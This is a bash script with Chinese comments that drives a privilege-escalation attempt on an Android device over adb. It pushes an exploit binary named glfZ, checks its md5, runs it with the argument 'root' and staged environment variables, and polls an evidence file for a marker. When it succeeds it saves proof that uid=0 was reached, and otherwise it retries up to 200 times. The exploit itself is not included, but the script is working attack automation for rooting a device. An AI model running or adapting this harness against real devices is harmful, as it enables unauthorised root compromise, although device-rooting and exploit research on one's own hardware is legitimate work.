#!/bin/bash
# A596: 常驻刷"落地"样本 —— 每次运行按 evidence 判定，命中 uid=0 立刻留存证据并退出
# 用法: bash tmp/root/run_cred.sh [最大尝试次数]
cd "$(dirname "$0")/../.." || exit 1
MAX=${1:-200}
DEV=192.168.31.142:5555
BIN=tmp/root/bin/glf.p114
EXP=fb84154cfedbb1c1303a5ad4626554be
LOG=tmp/root/cred_attempts.log
E="$(grep -oP 'ENVS="\K[^"]+' tmp/root/stage7.sh) G12_MMAP_EV=1"

wait_dev() {   # 返回 0=就绪
  local i U
  for i in $(seq 1 400); do
    adb connect $DEV >/dev/null 2>&1
    U=$(timeout 6 adb -s $DEV shell 'cut -d. -f1 /proc/uptime' 2>/dev/null | tr -d '\r')
    if [ -n "$U" ] && [ "$U" -gt 20 ] 2>/dev/null; then echo "up=$U"; return 0; fi
    if ! ping -c1 -W2 192.168.31.142 >/dev/null 2>&1; then echo "ping-fail"; else echo "boot"; fi
    sleep 20
  done
  return 1
}

for A in $(seq 1 "$MAX"); do
  echo "===== attempt $A $(date +%H:%M:%S) =====" | tee -a $LOG
  if ! wait_dev; then
    echo "device-not-back after long wait" | tee -a $LOG
    sleep 60
  fi
  M=$(timeout 20 adb -s $DEV shell "md5sum /data/local/tmp/glfZ 2>/dev/null" | cut -d' ' -f1 | tr -d '\r')
  if [ "$M" != "$EXP" ]; then
    timeout 60 adb -s $DEV push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
    M=$(timeout 20 adb -s $DEV shell "md5sum /data/local/tmp/glfZ 2>/dev/null" | cut -d' ' -f1 | tr -d '\r')
  fi
  echo "md5=$M" | tee -a $LOG
  [ "$M" != "$EXP" ] && { echo "push-failed" | tee -a $LOG; sleep 10; continue; }

  timeout 20 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null; rm -f /data/local/tmp/gl_ev.bin /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 25 adb -s $DEV shell "cd /data/local/tmp && $E nohup ./glfZ root >/dev/null 2>&1 &" >/dev/null 2>&1

  HIT=0
  for k in $(seq 1 25); do
    sleep 0.4
    R=$(timeout 6 adb -s $DEV shell 'od -A n -t x4 /data/local/tmp/gl_ev.bin 2>/dev/null | head -2 | tr -s " "' 2>/dev/null | tr -d '\r' | tr '\n' ' ')
    [ -z "$(echo "$R" | tr -d ' ')" ] && continue
    echo "ev[$k]: $R" >> $LOG
    case "$R" in *"47530000"*) HIT=1; break ;; esac
  done

  echo "--- ev ---" | tee -a $LOG
  timeout 10 adb -s $DEV shell 'od -A n -t x4 /data/local/tmp/gl_ev.bin 2>/dev/null | head -2 | tr -s " "' 2>/dev/null | tr -d '\r' | tee -a $LOG
  echo "--- /proc ---" | tee -a $LOG
  P=$(timeout 8 adb -s $DEV shell 'pidof glfZ' 2>/dev/null | tr -d '\r')
  [ -n "$P" ] && timeout 8 adb -s $DEV shell "grep -E '^(Name|Uid)' /proc/$P/status" 2>/dev/null | tr -d '\r' | tee -a $LOG
  echo "--- marks ---" | tee -a $LOG
  timeout 10 adb -s $DEV shell 'tr "|" "\n" < /sdcard/gl_marks.txt 2>/dev/null | tail -4' 2>/dev/null | tr -d '\r' | tee -a $LOG

  if [ "$HIT" = "1" ]; then
    echo "★★★ HIT: uid=0 recorded (attempt $A)" | tee -a $LOG
    timeout 20 adb -s $DEV shell 'cat /proc/$(pidof glfZ)/status 2>/dev/null | head -8' > tmp/root/HIT_proc_$A.txt 2>&1
    exit 0
  fi
  timeout 10 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null' >/dev/null 2>&1
done
echo "attempts exhausted without hit" | tee -a $LOG
exit 1
